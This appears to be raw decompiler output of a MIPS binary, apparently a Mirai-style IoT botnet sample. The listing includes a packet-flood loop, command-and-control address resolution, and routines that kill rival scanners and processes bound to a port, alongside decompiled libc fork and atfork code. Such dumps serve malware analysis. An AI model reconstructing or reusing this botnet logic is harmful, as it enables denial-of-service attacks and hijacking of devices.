      uVar4 = (ushort)((uVar7 & 0xff) << 8) | (ushort)(uVar7 >> 8) & 0xff;
    }
    *(ushort *)param_2->sa_data = uVar4;
    local_2c = socket(2,1,0x11);
    piVar5[iVar15] = local_2c;
    if (local_2c == -1) {
      return;
    }
    local_50.sa_data._0_2_ = uVar3;
    local_50.sa_family = 2;
    local_50.sa_data[2] = '\0';
    local_50.sa_data[3] = '\0';
    local_50.sa_data[4] = '\0';
    local_50.sa_data[5] = '\0';
    bind(local_2c,local_30,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar8._0_2_ = param_2[1].sa_family;
      uVar8._2_1_ = param_2[1].sa_data[0];
      uVar8._3_1_ = param_2[1].sa_data[1];
      uVar7 = rand_next();
      uVar7 = (uVar7 >> ((byte)param_2[1].sa_data[2] & 0x1f)) +
              (((uVar8 >> 0x10) << 0x18 | (uVar8 >> 0x18) << 0x10) >> 0x10) +
              ((uVar8 & 0xff) << 8 | uVar8 >> 8 & 0xff) * 0x10000;
      *(uint *)(param_2->sa_data + 2) =
           (((uVar7 >> 0x10) << 0x18 | (uVar7 >> 0x18) << 0x10) >> 0x10) +
           ((uVar7 & 0xff) << 8 | uVar7 >> 8 & 0xff) * 0x10000;
    }
    connect(local_2c,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  local_38 = (uint)(char)local_34;
  uVar7 = local_40 & 0xff;
  uVar6 = local_40 & 0xff;
  piVar1 = piVar5;
  puVar2 = local_3c;
  do {
    do {
      puVar14 = puVar2;
      piVar11 = piVar1;
      piVar1 = piVar5;
      puVar2 = local_3c;
    } while (piVar11 == piVar5 + param_1);
    if (__s == (char *)0x0) {
      __buf = (char *)*puVar14;
      if (local_38 != 0) {
        rand_str(__buf,sVar12);
      }
      if (uVar7 == 0) goto LAB_0040618c;
      sVar9 = 0;
      while ((int)sVar9 < (int)uVar6) {
        local_40 = sVar9;
        send(*piVar11,__buf,sVar12,0x4000);
        sVar9 = local_40 + 1;
      }
    }
    else {
      sVar9 = strlen(__s);
      sVar12 = sVar9 & 0xffff;
      __buf = __s;
      if (uVar7 == 0) {
LAB_0040618c:
        send(*piVar11,__buf,sVar12,0x4000);
      }
      else {
        uVar8 = sVar9 & 0xffff;
        for (iVar15 = 0; iVar15 < (int)uVar6; iVar15 = iVar15 + 1) {
          local_40 = uVar8;
          send(*piVar11,__s,uVar8,0x4000);
          uVar8 = local_40;
        }
      }
    }
    piVar1 = piVar11 + 1;
    puVar2 = puVar14 + 1;
  } while( true );
}

// ---- huawei_kill @ 00406224 ----

void huawei_kill(void)

{
  kill(*(__pid_t *)PTR_huawei_scanner_pid_004a54e8,9);
  return;
}

// ---- teardown_connection @ 00406284 ----

void teardown_connection(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_fd_serv_004a5360;
  if (*(int *)PTR_fd_serv_004a5360 != -1) {
    close(*(int *)PTR_fd_serv_004a5360);
  }
  *(undefined4 *)puVar1 = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 004062e4 ----

void resolve_cnc_addr(void)

{
  undefined *puVar1;
  char *__cp;
  int iVar2;
  byte *pbVar3;
  uint uVar4;
  in_addr local_18 [3];
  
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar2 = inet_aton(__cp,local_18);
  puVar1 = PTR_srv_addr_004a5378;
  if (iVar2 == 0) {
    pbVar3 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar3 != (byte *)0x0) {
      iVar2 = *(int *)(pbVar3 + 4);
      uVar4 = rand_next();
      puVar1 = PTR_srv_addr_004a5378;
      if (*pbVar3 == 0) {
        trap(7);
      }
      *(undefined4 *)(PTR_srv_addr_004a5378 + 4) =
           *(undefined4 *)(iVar2 + (uVar4 % (uint)*pbVar3) * 4);
      resolv_entries_free(pbVar3);
      *(undefined2 *)(puVar1 + 2) = 0x2be2;
    }
  }
  else {
    *(in_addr_t *)(PTR_srv_addr_004a5378 + 4) = local_18[0].s_addr;
    *(undefined2 *)(puVar1 + 2) = 0x2be2;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 004069f8 ----

void nvr_scanner_kill(void)

{
  kill(*(__pid_t *)PTR_nvr_scanner_pid_004a54ec,9);
  return;
}

// ---- killer_kill_by_port @ 00407524 ----

bool killer_kill_by_port(uint param_1)

{
  byte bVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  byte *pbVar7;
  char *pcVar8;
  DIR *__dirp;
  dirent64 *pdVar9;
  ssize_t sVar10;
  DIR *__dirp_00;
  __pid_t __pid;
  bool bVar11;
  int iVar12;
  char acStack_2260 [4096];
  char acStack_1260 [4096];
  byte local_260 [516];
  undefined2 local_5c;
  undefined2 local_5a;
  undefined1 local_58;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  byte *local_38;
  undefined *local_34;
  int local_30;
  
  memset(acStack_1260,0,0x1000);
  memset(acStack_2260,0,0x1000);
  memset(local_260,0,0x201);
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  local_40 = 0;
  util_itoa((param_1 & 0xff) << 8 | param_1 >> 8 & 0xff,0x10,&local_5c);
  iVar3 = util_strlen(&local_5c);
  if (iVar3 == 2) {
    local_58 = 0;
    local_5a = local_5c;
    local_5c = 0x3030;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar3 = open64(PTR_LAB_004a5340 + 0x56c8,0);
  if (iVar3 != -1) {
LAB_00407678:
    do {
      do {
        do {
          iVar4 = util_fdgets(local_260,0x200,iVar3);
          if (iVar4 == 0) goto LAB_004077f4;
          iVar4 = 0;
          do {
            iVar6 = iVar4;
            bVar1 = local_260[iVar6];
            if (bVar1 == 0) goto LAB_00407678;
            iVar4 = iVar6 + 1;
          } while (bVar1 != 0x3a);
          iVar4 = iVar6 + 2;
          do {
            iVar12 = iVar4;
            iVar4 = iVar12 + 1;
          } while ((local_260[iVar12] & 0xdf) != 0);
          local_260[iVar12] = 0;
          local_38 = local_260 + iVar6 + 2;
          uVar5 = util_strlen();
          iVar6 = util_stristr(local_38,uVar5,&local_5c);
        } while (iVar6 == -1);
        pbVar7 = local_260 + iVar4;
        bVar2 = false;
        bVar11 = false;
        iVar6 = 0;
        while( true ) {
          bVar1 = pbVar7[1];
          iVar4 = iVar4 + 1;
          if (bVar1 == 0) break;
          if ((bVar1 == 0x20) || (bVar1 == 9)) {
            pbVar7 = pbVar7 + 1;
            bVar11 = true;
          }
          else if (bVar11) {
            iVar6 = iVar6 + 1;
            if (iVar6 == 1) {
              bVar2 = (bool)(bVar2 | pbVar7[2] == 0x41);
            }
            else if (iVar6 == 7) break;
            pbVar7 = pbVar7 + 1;
            bVar11 = false;
          }
          else {
            pbVar7 = pbVar7 + 1;
          }
        }
        iVar6 = iVar4;
      } while (!bVar2);
      for (; (local_260[iVar6] & 0xdf) != 0; iVar6 = iVar6 + 1) {
      }
      pbVar7 = local_260 + iVar4;
      local_260[iVar6] = 0;
      iVar4 = util_strlen(pbVar7);
    } while (0xf < iVar4);
    util_strcpy(&local_4c,pbVar7);
LAB_004077f4:
    close(iVar3);
    local_38 = (byte *)&local_4c;
    iVar3 = util_strlen(local_38);
    if (iVar3 != 0) {
      bVar2 = false;
      pcVar8 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar8);
      if (__dirp != (DIR *)0x0) {
        local_34 = PTR_translit_to_tbl_872__004a5400 + -0x7218;
        while ((pdVar9 = readdir64(__dirp), pdVar9 != (dirent64 *)0x0 && (!bVar2))) {
          if ((byte)(pdVar9->d_name[0] - 0x30U) < 10) {
            pcVar8 = pdVar9->d_name;
            uVar5 = table_retrieve_val(0xc,0);
            util_strcpy(acStack_1260,uVar5);
            iVar3 = util_strlen(acStack_1260);
            util_strcpy(acStack_1260 + iVar3,pcVar8);
            iVar3 = util_strlen(acStack_1260);
            uVar5 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_1260 + iVar3,uVar5);
            sVar10 = readlink(acStack_1260,acStack_2260,0x1000);
            if (sVar10 != -1) {
              uVar5 = table_retrieve_val(0xc,0);
              util_strcpy(acStack_1260,uVar5);
              iVar3 = util_strlen(acStack_1260);
              util_strcpy(acStack_1260 + iVar3,pcVar8);
              iVar3 = util_strlen(acStack_1260);
              uVar5 = table_retrieve_val(0xe,0);
              util_strcpy(acStack_1260 + iVar3,uVar5);
              __dirp_00 = opendir(acStack_1260);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar9 = readdir64(__dirp_00), pdVar9 != (dirent64 *)0x0 && (!bVar2))) {
                  util_zero(acStack_2260,0x1000);
                  uVar5 = table_retrieve_val(0xc,0);
                  util_strcpy(acStack_1260,uVar5);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,pcVar8);
                  local_30 = util_strlen(acStack_1260);
                  uVar5 = table_retrieve_val(0xe,0);
                  util_strcpy(acStack_1260 + local_30,uVar5);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,local_34);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,pdVar9->d_name);
                  sVar10 = readlink(acStack_1260,acStack_2260,0x1000);
                  if (sVar10 != -1) {
                    uVar5 = util_strlen(acStack_2260);
                    iVar3 = util_stristr(acStack_2260,uVar5,local_38);
                    if (iVar3 != -1) {
                      bVar2 = true;
                      __pid = util_atoi(pcVar8,10);
                      kill(__pid,9);
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return bVar2;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return false;
}

// ---- kill @ 00408cdc ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    return 0xfc5;
  }
  iVar1 = (*(code *)PTR___syscall_error_004a55dc)();
  return iVar1;
}

// ---- __isoc23_strtol @ 00409e0c ----

void __isoc23_strtol(void)

{
  undefined4 in_HW_ULR;
  
  getHWRegister(in_HW_ULR);
  ____strtol_l_internal();
  return;
}

// ---- __isoc23_strtol_l @ 0040a524 ----

void __isoc23_strtol_l(void)

{
  ____strtol_l_internal();
  return;
}

// ---- __malloc_fork_lock_parent @ 0040fee4 ----

void __malloc_fork_lock_parent(void)

{
  undefined *puVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  puVar1 = PTR_004a5304;
  if (PTR_004a5304[-0x78b0] != '\0') {
    SYNC(0);
    iVar2 = *(int *)(PTR_004a5304 + -0x78ac);
    if (iVar2 == 0) {
      *(undefined4 *)(PTR_004a5304 + -0x78ac) = 1;
      SYNC(0);
    }
    SYNC(0);
    if (iVar2 != 0) {
      __lll_lock_wait_private(puVar1 + -0x78ac);
    }
    piVar4 = (int *)(PTR_004a539c + 0x4420);
    piVar3 = piVar4;
    do {
      SYNC(0);
      iVar2 = *piVar3;
      if (iVar2 == 0) {
        *piVar3 = 1;
        SYNC(0);
      }
      SYNC(0);
      if (iVar2 != 0) {
        __lll_lock_wait_private(piVar3);
      }
      piVar3 = (int *)piVar3[0x111];
    } while (piVar3 != piVar4);
  }
  return;
}

// ---- __malloc_fork_unlock_parent @ 0040ffc4 ----

void __malloc_fork_unlock_parent(void)

{
  undefined *puVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (PTR_004a5304[-0x78b0] != '\0') {
    piVar4 = (int *)(PTR_004a539c + 0x4420);
    piVar3 = piVar4;
    do {
      SYNC(0);
      iVar2 = *piVar3;
      *piVar3 = 0;
      if (1 < iVar2) {
        __lll_lock_wake_private(piVar3);
      }
      puVar1 = PTR_004a5304;
      piVar3 = (int *)piVar3[0x111];
    } while (piVar3 != piVar4);
    SYNC(0);
    iVar2 = *(int *)(PTR_004a5304 + -0x78ac);
    *(undefined4 *)(PTR_004a5304 + -0x78ac) = 0;
    if (1 < iVar2) {
      __lll_lock_wake_private(puVar1 + -0x78ac);
      return;
    }
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 0041008c ----

void __malloc_fork_unlock_child(void)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 in_HW_ULR;
  
  if (PTR_004a5304[-0x78b0] != '\0') {
    iVar3 = getHWRegister(in_HW_ULR);
    puVar6 = *(undefined4 **)(PTR_004a5f88 + iVar3);
    *(undefined4 *)(PTR_004a5304 + -0x78a4) = 0;
    if (puVar6 != (undefined4 *)0x0) {
      puVar6[0x113] = 1;
    }
    puVar1 = PTR_004a5304;
    puVar4 = (undefined4 *)(PTR_004a539c + 0x4420);
    *(undefined4 *)(PTR_004a5304 + -0x78a8) = 0;
    puVar2 = puVar4;
    do {
      *puVar2 = 0;
      if (puVar6 != puVar2) {
        uVar5 = *(undefined4 *)(puVar1 + -0x78a8);
        puVar2[0x113] = 0;
        *(undefined4 **)(puVar1 + -0x78a8) = puVar2;
        puVar2[0x112] = uVar5;
      }
      puVar2 = (undefined4 *)puVar2[0x111];
    } while (puVar2 != puVar4);
    *(undefined4 *)(PTR_004a5304 + -0x78ac) = 0;
  }
  return;
}

// ---- fork @ 00414f10 ----
__pid_t fork(void)

{
  char cVar1;
  bool bVar2;
  undefined *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  int iVar6;
  uint uVar7;
  uint *puVar8;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  int *piVar12;
  int *piVar13;
  undefined4 *puVar14;
  undefined *puVar15;
  undefined4 uVar16;
  undefined4 *puVar17;
  undefined4 in_HW_ULR;
  undefined8 uVar18;
  
  puVar3 = PTR___stack_chk_guard_004a5300;
  iVar6 = *(int *)PTR___stack_chk_guard_004a5300;
  iVar9 = getHWRegister(in_HW_ULR);
  iVar9 = *(int *)(iVar9 + -0x74e0);
  bVar2 = iVar9 != 0;
  uVar18 = __run_prefork_handlers(bVar2);
  uVar10 = (undefined4)((ulonglong)uVar18 >> 0x20);
  if (iVar9 == 0) {
    iVar9 = _Fork();
    if (iVar9 != 0) {
      iVar11 = getHWRegister(in_HW_ULR);
      uVar16 = *(undefined4 *)(PTR_004a5fac + iVar11);
      puVar15 = PTR_004a5fac;
LAB_00415234:
      __run_postfork_handlers(2,bVar2,(int)uVar18,uVar10);
      if (iVar9 < 0) {
        iVar11 = getHWRegister(in_HW_ULR);
        *(undefined4 *)(puVar15 + iVar11) = uVar16;
      }
      goto LAB_00415260;
    }
    *(int *)PTR___fork_generation_004a56e8 = *(int *)PTR___fork_generation_004a56e8 + 4;
  }
  else {
    _IO_list_lock();
    if (PTR___malloc_fork_lock_parent_004a5710 != (undefined *)0x0) {
      __malloc_fork_lock_parent();
    }
    iVar9 = _Fork();
    puVar15 = PTR_004a5fac;
    if (iVar9 != 0) {
      iVar11 = getHWRegister(in_HW_ULR);
      uVar16 = *(undefined4 *)(PTR_004a5fac + iVar11);
      if (PTR___malloc_fork_unlock_parent_004a5730 != (undefined *)0x0) {
        __malloc_fork_unlock_parent();
      }
      _IO_list_unlock();
      goto LAB_00415234;
    }
    *(int *)PTR___fork_generation_004a56e8 = *(int *)PTR___fork_generation_004a56e8 + 4;
    *(undefined4 *)PTR___nptl_nthreads_004a554c = 1;
    *(undefined4 *)PTR__dl_stack_cache_lock_004a5714 = 0;
    *(undefined4 *)PTR___default_pthread_attr_lock_004a5718 = 0;
    if (PTR___malloc_fork_unlock_child_004a571c != (undefined *)0x0) {
      __malloc_fork_unlock_child();
    }
    for (iVar9 = _IO_iter_begin(); iVar11 = _IO_iter_end(), iVar9 != iVar11;
        iVar9 = _IO_iter_next(iVar9)) {
      puVar8 = (uint *)_IO_iter_file(iVar9);
      if ((*puVar8 & 0x8000) == 0) {
        iVar11 = _IO_iter_file(iVar9);
        puVar17 = *(undefined4 **)(iVar11 + 0x48);
        *puVar17 = 0;
        puVar17[1] = 0;
        puVar17[2] = 0;
      }
    }
    _IO_list_resetlock();
  }
  puVar4 = PTR__dl_load_tls_lock_004a56f0;
  puVar15 = PTR__dl_load_lock_004a56ec;
  *(undefined4 *)PTR__dl_load_lock_004a56ec = 0;
  *(undefined4 *)(puVar15 + 4) = 0;
  *(undefined4 *)(puVar15 + 8) = 0;
  *(undefined4 *)(puVar15 + 0xc) = 1;
  *(undefined4 *)(puVar15 + 0x10) = 0;
  *(undefined4 *)(puVar15 + 0x14) = 0;
  *(undefined4 *)puVar4 = 0;
  *(undefined4 *)(puVar4 + 4) = 0;
  *(undefined4 *)(puVar4 + 8) = 0;
  *(undefined4 *)(puVar4 + 0xc) = 1;
  *(undefined4 *)(puVar4 + 0x10) = 0;
  *(undefined4 *)(puVar4 + 0x14) = 0;
  puVar4 = PTR__dl_stack_used_004a56f8;
  puVar15 = PTR__dl_in_flight_stack_004a56f4;
  iVar9 = getHWRegister(in_HW_ULR);
  uVar7 = *(uint *)PTR__dl_in_flight_stack_004a56f4;
  if (uVar7 == 0) {
    puVar17 = *(undefined4 **)PTR__dl_stack_used_004a56f8;
  }
  else {
    piVar12 = (int *)(uVar7 & 0xfffffffe);
    if ((uVar7 & 1) == 0) {
      iVar11 = *piVar12;
      piVar12 = (int *)piVar12[1];
      *(int **)(iVar11 + 4) = piVar12;
      *piVar12 = iVar11;
      *(undefined4 *)puVar15 = 0;
      puVar17 = *(undefined4 **)puVar4;
    }
    else {
      puVar17 = *(undefined4 **)PTR__dl_stack_used_004a56f8;
      piVar13 = (int *)puVar17[1];
      puVar8 = (uint *)PTR__dl_stack_used_004a56f8;
      puVar14 = puVar17;
      if (piVar13 == (int *)PTR__dl_stack_used_004a56f8) {
        puVar14 = *(undefined4 **)PTR__dl_stack_cache_004a5700;
        piVar13 = (int *)puVar14[1];
        puVar8 = (uint *)PTR__dl_stack_cache_004a5700;
        if (piVar13 != (int *)PTR__dl_stack_cache_004a5700) goto LAB_00415358;
      }
      else {
LAB_00415358:
        if (piVar12 != piVar13) {
          __libc_assert_fail(PTR_LAB_004a5340 + 0x6b10,PTR_LAB_004a5340 + 0x6af8,0x53,
                             PTR_LAB_004a5340 + 0x6b28);
        }
        *piVar12 = (int)puVar14;
        piVar12[1] = (int)puVar8;
        *puVar8 = (uint)piVar12;
        puVar17 = *(undefined4 **)puVar4;
      }
      *(undefined4 *)puVar15 = 0;
    }
  }
  puVar15 = PTR__dl_stack_cache_actsize_004a56fc;
  if (puVar17 != (undefined4 *)puVar4) {
    do {
      if ((undefined4 *)(iVar9 + -0x74e0) == puVar17 + -0x18) {
LAB_00415038:
        puVar17 = (undefined4 *)*puVar17;
      }
      else {
        iVar11 = *(int *)puVar15;
        cVar1 = *(char *)(puVar17 + 0x6a);
        puVar17[2] = 0;
        *(int *)puVar15 = puVar17[0x81] + iVar11;
        if (cVar1 == '\0') goto LAB_00415038;
        puVar14 = puVar17 + 0x4b;
        memset(puVar17 + 10,0,0x100);
        *(undefined1 *)(puVar17 + 0x6a) = 0;
        do {
          if ((void *)*puVar14 != (void *)0x0) {
            memset((void *)*puVar14,0,0x100);
            *(undefined1 *)(puVar17 + 0x6a) = 1;
          }
          puVar14 = puVar14 + 1;
        } while (puVar14 != puVar17 + 0x6a);
        puVar17 = (undefined4 *)*puVar17;
      }
      puVar5 = PTR__dl_stack_cache_004a5700;
    } while (puVar17 != (undefined4 *)puVar4);
    if (*(undefined **)puVar4 != puVar4) {
      *(undefined **)(*(undefined **)puVar4 + 4) = PTR__dl_stack_cache_004a5700;
      piVar12 = *(int **)(puVar4 + 4);
      iVar11 = *(int *)puVar5;
      *piVar12 = iVar11;
      *(int **)(iVar11 + 4) = piVar12;
      *(undefined4 *)puVar5 = *(undefined4 *)puVar4;
    }
  }
  puVar15 = PTR__dl_stack_user_004a5704;
  iVar11 = *(int *)(iVar9 + -0x7480);
  piVar12 = *(int **)(iVar9 + -0x747c);
  cVar1 = *(char *)(iVar9 + -0x72d6);
  *(int **)(iVar11 + 4) = piVar12;
  *piVar12 = iVar11;
  *(undefined **)(puVar4 + 4) = puVar4;
  *(undefined **)puVar4 = puVar4;
  *(undefined **)(puVar15 + 4) = puVar15;
  *(undefined **)puVar15 = puVar15;
  if (cVar1 == '\0') {
    *(undefined **)(iVar9 + -0x7480) = puVar4;
    *(undefined **)(iVar9 + -0x747c) = puVar4;
    *(int *)(puVar4 + 4) = iVar9 + -0x7480;
    SYNC(0);
    *(int *)puVar4 = iVar9 + -0x7480;
  }
  else {
    *(undefined **)(iVar9 + -0x7480) = puVar15;
    *(undefined **)(iVar9 + -0x747c) = puVar15;
    *(int *)(puVar15 + 4) = iVar9 + -0x7480;
    SYNC(0);
    *(int *)puVar15 = iVar9 + -0x7480;
  }
  iVar9 = 0;
  __run_postfork_handlers(1,bVar2,(int)uVar18,uVar10);
LAB_00415260:
  if (iVar6 == *(int *)puVar3) {
    return iVar9;
  }
  __stack_chk_fail();
}

// ---- __register_atfork @ 00415450 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined4 *puVar3;
  int iVar4;
  uint uVar5;
  undefined *__ptr;
  int iVar6;
  uint uVar7;
  
  puVar1 = PTR_004a5304;
  SYNC(0);
  iVar4 = *(int *)(PTR_004a5304 + -0x7890);
  if (iVar4 == 0) {
    *(undefined4 *)(PTR_004a5304 + -0x7890) = 1;
    SYNC(0);
  }
  SYNC(0);
  if (iVar4 != 0) {
    __lll_lock_wait_private(puVar1 + -0x7890);
  }
  puVar2 = PTR_004a5304;
  if (*(int *)(PTR_004a5304 + -0x7888) == 0 && *(int *)(PTR_004a5304 + -0x7884) == 0) {
    iVar6 = 0;
    *(undefined4 *)(PTR_004a5304 + -0x787c) = 0x30;
    *(undefined **)(puVar2 + -0x7878) = PTR_004a5304 + -0x7870;
    iVar4 = 0;
LAB_00415500:
    puVar3 = (undefined4 *)(*(int *)(puVar2 + -0x7878) + (iVar4 + iVar6) * 8);
  }
  else {
    if (*(int *)(PTR_004a5304 + -0x787c) == -1) goto LAB_0041563c;
    iVar6 = *(int *)(PTR_004a5304 + -0x7880);
    iVar4 = iVar6 << 1;
    if (iVar6 != *(int *)(PTR_004a5304 + -0x787c)) goto LAB_00415500;
    iVar4 = __libc_dynarray_emplace_enlarge(PTR_004a5304 + -0x7880,PTR_004a5304 + -0x7870,0x18);
    __ptr = *(undefined **)(puVar2 + -0x7878);
    if (iVar4 == 0) {
      if (__ptr != puVar2 + -0x7870) {
        free(__ptr);
      }
      *(undefined **)(puVar2 + -0x7878) = puVar2 + -0x7870;
      *(undefined4 *)(puVar2 + -0x7880) = 0;
      *(undefined4 *)(puVar2 + -0x787c) = 0xffffffff;
      goto LAB_0041563c;
    }
    iVar6 = *(int *)(puVar2 + -0x7880);
    puVar3 = (undefined4 *)(__ptr + iVar6 * 0x18);
  }
  *(int *)(puVar2 + -0x7880) = iVar6 + 1;
  if (puVar3 != (undefined4 *)0x0) {
    uVar5 = *(uint *)(puVar2 + -0x7888);
    iVar4 = *(int *)(puVar2 + -0x7884);
    *puVar3 = param_1;
    uVar7 = uVar5 + 1;
    puVar3[1] = param_2;
    puVar3[2] = param_3;
    iVar4 = (uint)(uVar7 < uVar5) + iVar4;
    puVar3[3] = param_4;
    if (uVar7 != 0 || iVar4 != 0) {
      *(uint *)(puVar2 + -0x7888) = uVar7;
      *(int *)(puVar2 + -0x7884) = iVar4;
      puVar3[4] = uVar7;
      puVar3[5] = iVar4;
      SYNC(0);
      iVar4 = *(int *)(puVar1 + -0x7890);
      *(undefined4 *)(puVar1 + -0x7890) = 0;
      if (1 < iVar4) {
        __lll_lock_wake_private(puVar1 + -0x7890);
      }
      return 0;
    }
    __libc_fatal(PTR_LAB_004a5340 + 0x6b38);
  }
LAB_0041563c:
  SYNC(0);
  iVar4 = *(int *)(puVar1 + -0x7890);
  *(undefined4 *)(puVar1 + -0x7890) = 0;
  if (1 < iVar4) {
    __lll_lock_wake_private(puVar1 + -0x7890);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 004156d8 ----

void __unregister_atfork(int param_1)

{
  int *piVar1;
  bool bVar2;
  undefined4 *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  undefined4 *puVar13;
  undefined4 *puVar14;
  undefined4 *puVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined4 uVar18;
  
  puVar4 = PTR_004a5304;
  SYNC(0);
  iVar11 = *(int *)(PTR_004a5304 + -0x7890);
  if (iVar11 == 0) {
    *(undefined4 *)(PTR_004a5304 + -0x7890) = 1;
    SYNC(0);
  }
  SYNC(0);
  if (iVar11 != 0) {
    __lll_lock_wait_private(puVar4 + -0x7890);
  }
  puVar5 = PTR_004a5304;
  iVar11 = *(int *)(PTR_004a5304 + -0x7880);
  if (iVar11 != 0) {
    iVar12 = 0;
    puVar7 = *(undefined4 **)(PTR_004a5304 + -0x7878);
    do {
      iVar12 = iVar12 + 1;
      if (param_1 == puVar7[3]) {
        puVar14 = *(undefined4 **)(PTR_004a5304 + -0x7878) + iVar11 * 6;
        puVar3 = puVar7;
        while (puVar9 = puVar3 + 6, puVar9 != puVar14) {
          piVar1 = puVar3 + 9;
          puVar15 = puVar3 + 10;
          puVar6 = puVar7;
          puVar3 = puVar9;
          if (*piVar1 != param_1) {
            do {
              puVar13 = puVar6;
              puVar8 = puVar9;
              puVar9 = puVar8 + 4;
              uVar18 = puVar8[1];
              uVar17 = puVar8[2];
              uVar16 = puVar8[3];
              *puVar13 = *puVar8;
              puVar13[1] = uVar18;
              puVar13[2] = uVar17;
              puVar13[3] = uVar16;
              puVar6 = puVar13 + 4;
            } while (puVar9 != puVar15);
            puVar7 = puVar7 + 6;
            uVar16 = puVar8[5];
            puVar13[4] = *puVar9;
            puVar13[5] = uVar16;
          }
        }
        if (puVar14 != puVar7) {
          bVar2 = false;
          uVar10 = 0;
          do {
            uVar10 = uVar10 + 1;
            if (iVar11 != 0) {
              iVar11 = iVar11 + -1;
              bVar2 = true;
            }
          } while (uVar10 < (uint)(((int)puVar14 - (int)puVar7 >> 3) * -0x55555555));
          if (bVar2) {
            *(int *)(puVar5 + -0x7880) = iVar11;
          }
        }
        break;
      }
      puVar7 = puVar7 + 6;
    } while (iVar11 != iVar12);
  }
  SYNC(0);
  iVar11 = *(int *)(puVar4 + -0x7890);
  *(undefined4 *)(puVar4 + -0x7890) = 0;
  if (1 < iVar11) {
    __lll_lock_wake_private(puVar4 + -0x7890);
    return;
  }
  return;
}

// ---- __run_prefork_handlers @ 00415888 ----

undefined8 __run_prefork_handlers(int param_1)

{
  uint *puVar1;
  undefined8 uVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  undefined4 *unaff_s1;
  uint uVar9;
  undefined *unaff_s3;
  uint unaff_s4;
  uint unaff_s5;
  
  puVar3 = PTR_004a5304;
  if (param_1 != 0) {
    SYNC(0);
    iVar5 = *(int *)(PTR_004a5304 + -0x7890);
    if (iVar5 == 0) {
      *(undefined4 *)(PTR_004a5304 + -0x7890) = 1;
      SYNC(0);
    }
    SYNC(0);
    if (iVar5 != 0) {
      __lll_lock_wait_private(puVar3 + -0x7890);
    }
  }
  puVar3 = PTR_004a5304;
  uVar6 = *(uint *)(PTR_004a5304 + -0x7880);
  uVar2 = *(undefined8 *)(PTR_004a5304 + -0x7888);
  if (uVar6 == 0) {
    return uVar2;
  }
  uVar7 = uVar6 - 1;
  uVar8 = uVar6;
  if (uVar6 <= uVar7) goto LAB_00415a20;
  unaff_s1 = (undefined4 *)(uVar7 * 2);
  uVar9 = uVar6;
LAB_00415938:
  puVar4 = PTR_004a5304;
  iVar5 = *(int *)(puVar3 + -0x7878);
  unaff_s1 = (undefined4 *)(iVar5 + ((int)unaff_s1 + uVar7) * 8);
  unaff_s4 = unaff_s1[4];
  unaff_s5 = unaff_s1[5];
  uVar8 = uVar7;
  if ((code *)*unaff_s1 != (code *)0x0) {
    unaff_s3 = PTR_004a5304;
    if (param_1 != 0) goto LAB_00415a2c;
    (*(code *)*unaff_s1)();
    uVar6 = *(uint *)(puVar3 + -0x7880);
    iVar5 = *(int *)(puVar3 + -0x7878);
    unaff_s3 = puVar4;
  }
LAB_00415974:
  iVar5 = iVar5 + uVar9 * 0x18;
  if (uVar8 == 0) {
    return uVar2;
  }
  do {
    uVar7 = uVar8 - 1;
    if (uVar7 < uVar6) {
      puVar1 = (uint *)(iVar5 + -0x1c);
      iVar5 = iVar5 + -0x18;
      if (*puVar1 < unaff_s5) break;
      if (*puVar1 == unaff_s5) goto LAB_004159fc;
    }
    else {
      iVar5 = __libc_dynarray_at_failure();
LAB_004159fc:
      if (*(uint *)(iVar5 + -8) < unaff_s4) break;
    }
    uVar8 = uVar7;
    if (uVar7 == 0) {
      return uVar2;
    }
  } while( true );
  uVar7 = uVar8 - 1;
  unaff_s1 = (undefined4 *)(uVar7 * 2);
  uVar9 = uVar8;
  if (uVar6 <= uVar7) {
LAB_00415a20:
    __libc_dynarray_at_failure();
    uVar9 = uVar8;
LAB_00415a2c:
    SYNC(0);
    iVar5 = *(int *)(unaff_s3 + -0x7890);
    *(undefined4 *)(unaff_s3 + -0x7890) = 0;
    if (iVar5 < 2) {
      (*(code *)*unaff_s1)();
    }
